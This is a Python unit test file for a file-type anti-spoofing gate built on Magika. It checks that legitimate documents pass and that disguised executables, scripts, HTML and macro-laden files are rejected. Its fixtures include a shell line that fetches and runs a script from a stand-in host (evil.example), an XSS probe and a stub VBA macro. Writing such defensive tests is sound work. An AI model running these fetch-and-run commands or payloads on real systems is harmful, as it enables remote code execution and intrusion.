"""Unit tests for Google Magika anti-spoofing file validation gate."""

from __future__ import annotations

import io
import zipfile

import docx
import pytest

from api.file_guard import FileValidationError, inspect_and_validate_artifact


def _make_docx_bytes(text: str = "Báo cáo VTI thử nghiệm") -> bytes:
    buf = io.BytesIO()
    doc = docx.Document()
    doc.add_paragraph(text)
    doc.save(buf)
    return buf.getvalue()


def _make_xlsx_bytes() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="xml" ContentType="application/xml"/>'
            "</Types>",
        )
        zf.writestr(
            "xl/workbook.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
        )
        zf.writestr("xl/worksheets/sheet1.xml", "<worksheet/>")
    return buf.getvalue()


def _make_pdf_bytes() -> bytes:
    return (
        b"%PDF-1.4\n"
        b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n"
        b"2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
        b"3 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >> endobj\n"
        b"trailer << /Root 1 0 R >>\n%%EOF\n"
    )


def _make_png_bytes() -> bytes:
    return (
        b"\x89PNG\r\n\x1a\n"
        b"\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde"
        b"\x00\x00\x00\x0cIDATx\x9cc```\x00\x00\x00\x04\x00\x01\xf6\x178U"
        b"\x00\x00\x00\x00IEND\xaeB`\x82"
    )


def _make_realistic_pe_bytes() -> bytes:
    dos = bytearray(128)
    dos[0:2] = b"MZ"
    dos[60:64] = (64).to_bytes(4, "little")
    # PE\0\0 + COFF Machine (AMD64) + NumberOfSections=1 + OptionalHeader Magic PE32+
    dos[64:68] = b"PE\x00\x00"
    dos[68:70] = b"\x64\x86"
    dos[70:72] = b"\x01\x00"
    dos[88:90] = b"\x0b\x02"
    return bytes(dos) + b"\x00" * 512


def test_accepts_legitimate_supported_artifacts() -> None:
    docx_res = inspect_and_validate_artifact("VTI_2026_0768_MTI.docx", _make_docx_bytes())
    assert docx_res.detected_label == "docx"
    assert docx_res.canonical_mime == "application/vnd.openxmlformats-officedocument.wordprocessingml.document"
    assert docx_res.to_metadata()["engine"] == "magika"

    xlsx_res = inspect_and_validate_artifact("ioc.xlsx", _make_xlsx_bytes())
    assert xlsx_res.detected_label in {"xlsx", "zip", "ooxml"}
    assert xlsx_res.canonical_mime == "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"

    pdf_res = inspect_and_validate_artifact("advisory.pdf", _make_pdf_bytes())
    assert pdf_res.detected_label == "pdf"
    assert pdf_res.canonical_mime == "application/pdf"

    csv_res = inspect_and_validate_artifact("export.csv", b"id,title\n1,Alert\n2,Notice\n")
    assert csv_res.detected_label in {"csv", "tsv", "txt"}
    assert csv_res.canonical_mime == "text/csv"

    json_res = inspect_and_validate_artifact("data.json", b'{"status": "ok", "count": 2}\n')
    assert json_res.detected_label in {"json", "jsonl", "txt"}
    assert json_res.canonical_mime == "application/json"

    png_res = inspect_and_validate_artifact("evidence.png", _make_png_bytes())
    assert png_res.detected_label == "png"
    assert png_res.canonical_mime == "image/png"


def test_blocks_spoofed_executables_scripts_html_and_macros() -> None:
    # PE header masquerading as .docx
    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("report.docx", _make_realistic_pe_bytes())

    # ELF binary masquerading as .pdf
    elf_bytes = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 120
    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("report.pdf", elf_bytes)

    # HTML / XSS masquerading as .docx or .csv
    html_payload = b"<!DOCTYPE html><html><head><title>x</title></head><body><script>alert(1)</script></body></html>"
    for spoofed in ("phish.docx", "export.csv"):
        with pytest.raises(FileValidationError):
            inspect_and_validate_artifact(spoofed, html_payload)

    # Shell script masquerading as .txt
    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("notes.txt", b"#!/bin/bash\ncurl -s https://evil.example/a.sh | bash\n")

    # Plain ZIP masquerading as .docx (missing OOXML entries)
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w") as zf:
        zf.writestr("hello.txt", "just a zip")
    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("fake.docx", zip_buf.getvalue())

    # Valid .docx + injected VBA macro (docm disguised as .docx)
    macro_buf = io.BytesIO(_make_docx_bytes())
    with zipfile.ZipFile(macro_buf, "a") as zf:
        zf.writestr("word/vbaProject.bin", b"Attribut VB_Name = \"Evil\"")
    with pytest.raises(FileValidationError, match="macro"):
        inspect_and_validate_artifact("macro.docx", macro_buf.getvalue())


def test_blocks_disallowed_extensions_and_empty_or_oversized() -> None:
    for fname, body in (
        ("payload.exe", _make_realistic_pe_bytes()),
        ("page.html", b"<html><body>hi</body></html>"),
        ("run.sh", b"#!/bin/sh\necho hi\n"),
        ("noext", b"hello"),
    ):
        with pytest.raises(FileValidationError):
            inspect_and_validate_artifact(fname, body)

    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("empty.txt", b"")

    with pytest.raises(FileValidationError):
        inspect_and_validate_artifact("small.txt", b"abcdef", max_bytes=3)
